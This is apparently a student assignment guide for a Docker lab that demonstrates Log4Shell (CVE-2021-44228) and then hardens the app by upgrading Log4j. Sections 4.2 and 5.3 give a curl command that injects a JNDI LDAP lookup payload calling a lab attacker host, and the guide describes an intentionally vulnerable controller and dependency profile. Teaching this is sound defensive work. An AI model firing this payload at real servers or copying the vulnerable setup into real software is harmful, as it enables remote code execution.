# Setup Instructions for Assignment 9: Log4Shell Exploitation and Hardening

## Overview
This setup guide provides comprehensive instructions to deploy, exploit, and secure a Java-based application affected by the Log4Shell vulnerability (CVE-2021-44228). The environment includes a Spring Boot app, a simulated malicious LDAP server, and two Maven build profiles for insecure and hardened configurations. Each configuration enables students to understand both the risks and remediation strategies related to the vulnerability.

---

## 1. Prerequisites
- Docker and Docker Compose installed
- Java JDK 8+ (optional if running outside Docker)
- Internet access for Maven dependencies

---

## 2. Repository Structure
```
├── deliverables/               # Reports and evidence
├── src/                        # Java source code and build artifacts
│   ├── LogController.java      # Controller exposing the vulnerable endpoint
│   ├── Log4ShellDemoApplication.java  # Main Spring Boot class
├── video/                      # Video demonstration of the assignment
│   └── DC08-CSCI8405_JGDAssignment09.mp4
├── docker-compose.yml          # Orchestrates the Java app and fake LDAP service
├── Dockerfile                  # Builds the Spring Boot application container
├── fake_ldap.py                # Minimal Python LDAP server used to simulate attack
├── pom.xml                     # Current active build configuration (copied from unsecure or hardened)
├── pom_hardened.xml            # Secure configuration with safe log4j versions and exclusions
├── pom_unsecure.xml            # Configuration containing known vulnerable dependencies
```

---

## 3. Step-by-Step Setup Instructions

### 3.1 Understand the Application Environment
Before starting, it is essential to understand the function of each component:

- **Spring Boot Application**: Built using `Log4ShellDemoApplication.java` and `LogController.java`, this service simulates an API vulnerable to Log4Shell. It logs the contents of incoming headers without sanitization, particularly the `X-Api-Version` header.
- **LogController.java**: Contains a vulnerable endpoint which logs user-supplied headers directly using Log4j. This is the target of the exploit.
- **Dockerfile**: Builds the application using Maven based on the configuration in `pom.xml`, and creates a container image to run the Spring Boot app.
- **docker-compose.yml**: Spins up two services — the vulnerable application and the fake LDAP server. This simulates a real-world Log4Shell attack scenario.
- **fake_ldap.py**: Acts as a malicious LDAP endpoint to capture the callback from the vulnerable application.
- **POM Files**: 
  - `pom_unsecure.xml`: Includes Log4j 2.14.1, a known vulnerable version.
  - `pom_hardened.xml`: Upgrades to Log4j 2.17.0 and implements exclusions to prevent JNDI attacks.
  - `pom.xml`: This is the active configuration, and should be copied from either secure or unsecure profiles as needed.

The Spring Boot application is designed to publish logs on startup and expose an HTTP API on port 8080. These logs include user headers, providing a surface for injecting the exploit.

---

### 3.2 Start the Vulnerable Environment
```bash
cp pom_unsecure.xml pom.xml
make start
```
This command activates the vulnerable Log4j configuration and builds the Docker containers. The environment will launch both the Spring Boot application and the fake LDAP server.

---

## 4. Exploiting the Vulnerability

### 4.1 About the Log4Shell Vulnerability
Log4Shell (CVE-2021-44228) is a critical remote code execution vulnerability found in Apache Log4j 2.x. It is triggered when the library logs user-controlled input that includes a JNDI lookup pattern such as `${jndi:ldap://...}`. When evaluated, Log4j attempts to fetch remote resources via protocols like LDAP or RMI, potentially allowing an attacker to execute arbitrary code.

In this simulation, we exploit the vulnerability by sending a specially crafted HTTP header to the Spring Boot app. The app logs this header without sanitization, triggering the JNDI lookup and causing a callback to the fake LDAP server.

The `curl` command used for simulation injects the malicious payload `${jndi:ldap://...}` into the `X-Api-Version` header of the HTTP request. The vulnerable server logs this input using Log4j, which initiates a JNDI request to the attacker-controlled LDAP server. If unpatched, this allows the attacker to potentially execute code remotely.

### 4.2 Simulate the Exploit
From a new terminal, run the following:
```bash
curl -H 'X-Api-Version: ${jndi:ldap://ldap-server:1389/a}' http://localhost:8080
```
This simulates an attacker injecting a JNDI payload. The application logs this header, triggering the JNDI lookup.

### 4.3 Monitor LDAP Server for Callback
Ensure `fake_ldap.py` is running in another terminal session. The LDAP service should log incoming requests:
```text
[+] Received connection from 172.18.0.3
[+] Data received: b'...'
```
This confirms the vulnerability was successfully exploited.

---

## 5. Hardening the Application

### 5.1 Apply the Hardened Configuration
```bash
cp pom_hardened.xml pom.xml
make reset
```
This replaces the vulnerable POM with a secure one, including:
- Updated Log4j version to 2.17.0+
- JNDI disabling flags
- SLF4J bridging for logging safety

### 5.2 Input Validation and Secure Coding
In addition to upgrading Log4j, it is critical to validate all user inputs before logging. The vulnerable `LogController.java` should be modified to sanitize or reject untrusted headers. Logging libraries should be configured to avoid resolving dynamic expressions such as `${}`.

This dual-layer defense — updating dependencies and enforcing input validation — ensures robust protection against Log4Shell and similar injection-based vulnerabilities.

### 5.3 Retest the Exploit
Re-run the curl command:
```bash
curl -H 'X-Api-Version: ${jndi:ldap://ldap-server:1389/a}' http://localhost:8080
```
The callback should no longer occur, proving the system is no longer exploitable.

### 5.4 Analysis of Key Files
- **`pom_unsecure.xml`**: Shows vulnerable dependency (`log4j-core:2.14.1`) without lookup mitigation.
- **`pom_hardened.xml`**: Implements secure practices like version upgrades, dependency exclusions, and bridges to safe logging libraries.
- **`Dockerfile`**: Builds the application with Maven. For best practice, consider applying non-root user execution, HEALTHCHECK directives, and image minimization.
- **`docker-compose.yml`**: Orchestrates both services. Important security improvements can include memory/pid limits and network segmentation.
- **`fake_ldap.py`**: Captures any remote callback initiated from JNDI lookups — a simulation of a real-world Log4Shell exploit.
- **`LogController.java`**: Shows insecure logging of unsanitized user input — the root cause of the vulnerability.
- **`Log4ShellDemoApplication.java`**: Initializes the Spring Boot environment.

---

## 6. Video Demonstration
The file `DC08-CSCI8405_JGDAssignment09.mp4` in the `video/` folder includes:
- Initial vulnerable app execution
- Exploit simulation and LDAP callbacks
- Transition to hardened setup
- Proof of vulnerability mitigation

---

## 7. Troubleshooting Tips
- If `make start` fails, run `docker-compose down -v` to clean up.
- Ensure ports 8080 (app) and 1389 (LDAP) are available.
- If on Windows or WSL, validate Docker volume compatibility.
- Use `docker-compose logs` for debugging container output.

---

## 8. Disclaimer
This project is intended strictly for academic use to understand and mitigate CVE-2021-44228 (Log4Shell). Never expose this vulnerable environment in a production or public setting.
